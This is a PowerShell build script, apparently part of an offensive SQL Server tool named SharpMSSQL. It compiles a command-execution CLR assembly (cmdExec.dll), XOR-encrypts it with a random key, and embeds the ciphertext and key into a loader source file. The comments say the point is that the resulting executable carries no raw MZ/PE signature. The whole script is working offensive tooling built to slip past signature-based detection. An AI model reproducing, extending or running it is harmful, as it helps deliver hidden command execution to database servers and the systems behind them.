# Build cmdExec.dll + XOR-obfuscate + embed into LoadDllModule.cs
#
# Usage:
#   .\Build.ps1                     Compile DLL to this folder
#   .\Build.ps1 -Install            Compile + XOR + patch LoadDllModule.cs
#   .\Build.ps1 -Install -KeepDll   Same, but keep cmdExec.dll on disk
#
# Notes:
#   The Microsoft.SqlServer.Server.* types live inside System.Data.dll on
#   .NET Framework 4.x — no separate SQL Server SDK required.
#
#   -Install generates a fresh random 8-byte XOR key every run, XORs the DLL
#   bytes, and writes BOTH the key and the ciphertext as byte[] literals
#   into LoadDllModule.cs. The exe then has no raw MZ/PE signature in it.

[CmdletBinding()]
param(
    [switch]$Install,
    [switch]$KeepDll
)

$ErrorActionPreference = 'Stop'

$scriptDir = $PSScriptRoot
$src = Join-Path $scriptDir "cmdExec.cs"
$dll = Join-Path $scriptDir "cmdExec.dll"

# ----- csc.exe (.NET Framework 4.x) -----
$csc = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
if (-not (Test-Path $csc)) {
    $csc = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe"
}
if (-not (Test-Path $csc)) {
    Write-Error "csc.exe not found. Install .NET Framework 4.x developer tools."
    exit 1
}
Write-Host "[*] csc.exe: $csc"

# Microsoft.SqlServer.Server.* types are inside System.Data.dll on .NET Framework
Write-Host "[*] Compiling $src -> $dll"
& $csc /nologo /target:library /platform:x64 /out:$dll /reference:System.Data.dll $src
if ($LASTEXITCODE -ne 0) {
    Write-Error "Compile failed"
    exit 1
}
$dllSize = (Get-Item $dll).Length
Write-Host "[+] DLL built: $dll ($dllSize bytes)"

if (-not $Install) {
    Write-Host "[i] Pass -Install to XOR-embed into LoadDllModule.cs"
    return
}

# ----- XOR -----
$plain = [IO.File]::ReadAllBytes($dll)

$rng = [System.Security.Cryptography.RandomNumberGenerator]::Create()
$key = New-Object byte[] 8
$rng.GetBytes($key)

$cipher = New-Object byte[] $plain.Length
for ($i = 0; $i -lt $plain.Length; $i++) {
    $cipher[$i] = $plain[$i] -bxor $key[$i % $key.Length]
}

Write-Host ("[+] XOR key (8 bytes): " + (($key | ForEach-Object { $_.ToString("X2") }) -join " "))
Write-Host "[+] Cipher length: $($cipher.Length) bytes"

# ----- Format as C# byte array literal (16 bytes per line) -----
function Format-ByteArray($bytes, $indent) {
    $sb = New-Object System.Text.StringBuilder
    for ($i = 0; $i -lt $bytes.Length; $i++) {
        if ($i -gt 0 -and ($i % 16) -eq 0) {
            [void]$sb.AppendLine(",")
            [void]$sb.Append($indent)
        } elseif ($i -gt 0) {
            [void]$sb.Append(", ")
        } else {
            [void]$sb.Append($indent)
        }
        [void]$sb.Append("0x" + $bytes[$i].ToString("X2"))
    }
    return $sb.ToString()
}

$indent = "            "
$keyLiteral    = Format-ByteArray $key    $indent
$cipherLiteral = Format-ByteArray $cipher $indent

# ----- Patch LoadDllModule.cs -----
$loader = Join-Path $scriptDir "..\SharpMSSQL\Modules\LoadDllModule.cs"
$loader = (Resolve-Path $loader).Path
Write-Host "[*] Patching $loader"

$content = Get-Content $loader -Raw

$keyPattern    = '(?s)// <XOR-KEY-BEGIN>.*?// <XOR-KEY-END>'
$cipherPattern = '(?s)// <XOR-CIPHER-BEGIN>.*?// <XOR-CIPHER-END>'

$keyBlock    = "// <XOR-KEY-BEGIN>`r`n" + $keyLiteral + "`r`n        // <XOR-KEY-END>"
$cipherBlock = "// <XOR-CIPHER-BEGIN>`r`n" + $cipherLiteral + "`r`n        // <XOR-CIPHER-END>"

$new = [regex]::Replace($content, $keyPattern,    $keyBlock)
$new = [regex]::Replace($new,     $cipherPattern, $cipherBlock)

if ($new -eq $content) {
    Write-Error "LoadDllModule.cs has no <XOR-KEY-*> / <XOR-CIPHER-*> markers to patch."
    exit 1
}

[IO.File]::WriteAllText($loader, $new, [System.Text.UTF8Encoding]::new($false))
Write-Host "[+] LoadDllModule.cs updated — rebuild SharpMSSQL.sln to take effect."

# ----- Cleanup -----
if (-not $KeepDll) {
    Remove-Item $dll -Force
    Write-Host "[*] Removed intermediate $dll (pass -KeepDll to keep it)"
}
